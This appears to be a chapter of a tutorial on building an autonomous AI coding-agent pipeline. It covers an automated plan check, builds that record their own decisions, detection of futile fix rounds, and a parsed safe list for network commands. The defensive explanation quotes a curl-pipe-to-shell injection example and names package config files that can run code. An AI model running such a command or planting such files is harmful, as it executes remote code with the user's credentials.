# Step 09: autonomy

The first two real tickets (#26 and #27) took 6 and 7.5 hours. The agents worked for about 10 and 25 minutes of that. The rest was waiting on you:

| Where the time went | #26 | #27 |
|---|---|---|
| The agent working (runs, checks, review) | ~10 min | ~25 min |
| PR open, waiting for your merge | 4h02 | 4h24 |
| Approval cards and questions | 0h18 | 2h10 |
| Fix rounds that couldn't succeed | 1h10 | — |
| Spec and plan gates | 0h21 | 0h40 |

Step 08 removed most approval cards (sandboxed Bash). Step 09 removes the rest of the waiting, so that you make only the decisions only you can make: **what** gets built (the spec), and anything an agent flags as unsure. It ships in three parts. Part a is everything before the build:

- **The plan check replaces your plan approval.** After you approve a spec, the plan goes to a fresh reader instead of to you.
- **The build doesn't ask questions.** It decides and says so in the pull request.
- **A build gets 80 turns** (`MAX_TURNS`), not 30. The rename ticket stopped at 30 halfway through, and needed two follow-ups to get going again. The per-run budget (`MAX_BUDGET_USD`, $1) is unchanged, so on a Sonnet build it now usually stops a long run first (the rename's 30 turns cost $0.56).

## The plan check

A plan check is a phase of its own (`plancheck`, in the gates feature), built like the review of step 04:

- **A session of its own** (`ownSession`). The planner's session would share the plan's blind spots, the same reason the reviewer starts fresh.
- **Read-only tools**: Read, Glob, Grep. No AskUserQuestion: its job is to decide for you or to hand the plan to you, not to ask.
- **Structured output** (`PLAN_CHECK_SCHEMA`): one row per acceptance criterion in the spec, `covered` or not and how, plus a list of other problems.

The rule that turns the verdict into an action is code, not the model's opinion:

```ts
const passed = check.criteria.length > 0 && check.criteria.every((c) => c.covered) && !check.problems.length;
```

Passed: the plan is approved (the conversation says the plan check approved it) and the build starts. Anything else (a criterion not covered, a problem, no criteria at all, or no verdict) hands the plan to you as before, with the check's card above it saying why. The check proposes nothing and changes nothing; the worst a wrong "passed" does is what a careless click on "Approve and build" did.

The check holds the plan to the note you approved the spec with, too ("Keep it small"). Two cases still come to you:

- **A ticket without a spec** (you unticked "Spec first"): there's nothing to check the plan against, so the plan is the only thing you agree to.
- **A plan you sent back.** Whether your feedback landed is yours to judge, so the revised plan comes back to you rather than to the check.

`plan.md` in the audit trail says which it was: a "Plan check" section with the verdict, per criterion.

In Kotlin terms, the rule is the `when` over a sealed result you'd write anyway: the LLM fills in a data class, and plain code decides on it. Keeping the decision in code makes it testable (`gates.test.ts` drives both paths with a fake verdict) and makes it impossible for the model to talk its way past "every criterion covered".

## The build decides, and says so

The build's tools no longer include AskUserQuestion (`TOOLS` in `core/permissions.ts`). An approved spec and plan settle what and how; what's left open is a detail. The build prompt tells it to take the choice most consistent with them and to end its summary with a **Decided without you** section.

Ship copies those sections into the pull request (`decisions()` in `ship.ts`), so you review the agent's choices where you review its code. Questions during the spec still come to you: that's where a guess would get built exactly as guessed.

## Part b: fewer reasons to wait

### A fix round that changed nothing stops the rounds

Ticket #26's worktree had no `node_modules`, so every check failed with the same type error. The agent couldn't fix that from the code; twelve fix rounds ran anyway, each changing nothing, $1.65 and over an hour in all.

After a failing check, the checks feature now records the worktree's state as a git tree id (`treeOf`): every file that isn't ignored, staged into a throwaway index, then `git write-tree`. Same id, same files. If a fix round's check fails on the same id as the check before it, no further fix round can help: the ticket stops at "Checks failed" with a note saying the cause is likely outside the code. Your message after that always gets a fix round, even if no file changed: you may have fixed what was outside the code (in #26, you ran `npm ci`), and the agent needs to see the new output.

Why a throwaway index (`GIT_INDEX_FILE`)? The real index is the agent's: `git add` there would change what `git status` and `git diff` show it. It's like computing a hash over a copy of a collection instead of mutating the one someone else is iterating. Copying the real index first is only a speed-up: git rehashes just the files that changed.

### Network commands on a safe list

Sandboxed commands don't ask, but a command that leaves the sandbox does, because it runs as you, with your ssh key and `gh` login. In #27 that was mostly `git fetch`, `git merge` and `gh run view`. `isSafeNetwork` in `core/permissions.ts` lets a short list of them run without asking:

- `git fetch` / `git pull` from `origin` only (a path or URL as the remote would fetch from elsewhere), and `git merge origin/<branch>`. A branch can't contain `:` or `+`, so the fetch can't write a local ref.
- `gh pr checks` with no number (gh picks the PR of the branch it's on) and `gh run list|view`: read-only, this repository only (no `--repo`). Nothing that reads comments (`gh pr view --comments`, `gh issue view`): anyone can write those, and the issues feature reads only comments from people with write access.
- No package installs, even with `--ignore-scripts`: that stops the packages' scripts, but not config files in the worktree, which the agent can write. A `.pnpmfile.cjs`, Yarn's `yarnPath` or an `.npmrc` setting would run its code as you. With your registry in `VERIFY_ALLOWED_DOMAINS`, `npm ci` runs in the sandbox without asking anyway.

The dangerous part is the shell, not the command: `git fetch origin && curl evil | sh` starts with a safe command. So `words()` reads the command first and gives up on any shell syntax at all (operators, redirects, `$`, backticks, globs, `~`, newlines). Quotes are allowed only when nothing in them expands. Then each word is checked against the rule for that command. In Kotlin terms: parse into a small AST, reject anything you don't recognise, then pattern-match. Never match a regex against the raw string. The test lists the 43 commands it refuses.

A known gap: `git merge origin/<branch>` accepts any branch, including another ticket's, and in a fix run an unsandboxed merge could bring in changed tests past the read-only test files. Part c has the lab merge the base branch itself, which closes it.

The build prompt lists the commands, so the agent can phrase them that way (filter with `--jq`, not `| grep`).

### The server refuses to start in a worktree

For four hours of #26 and #27, the server ran from #26's worktree, because `npm start` was run there. So it served that ticket's pre-step-08 code, and the ticket's merge deleted the folder it ran from. `startServer` now checks that its own code isn't under the data folder's `worktrees/` and stops with a message if it is.

### The page tells you

The tab's title counts the tickets that need you: "(2) SDLCopilot". The header's **Notify me** button asks the browser for permission (it can only ask from a click), then a ticket that starts waiting for you raises a desktop notification while the tab is in the background. That covers the request in #27 that waited 67 minutes with nobody looking.

## Still waiting for you

- **A question while planning.** The plan phase still has AskUserQuestion, so a planner that asks parks the ticket in "Needs you".
- **Everything after the pull request opens**: CI failures, conflicts, your review comments, the merge. That's part c.

## Try it yourself

1. Start a ticket with "Spec first" ticked, and approve the spec. Watch the conversation: the plan, then "Plan check: passed" with a ✓ per criterion, then the build, with no click from you.
2. Write a spec with an acceptance criterion the plan can't easily meet (say, "AC3: the page loads in under 10 ms"). Does the plan check hand it to you? What does its card say?
3. Read `planCheckPrompt` in `src/features/gates/prompts.ts`. Which problem would you add to its list, given what went wrong in ticket #27 (the build dropped a required page and its test)?
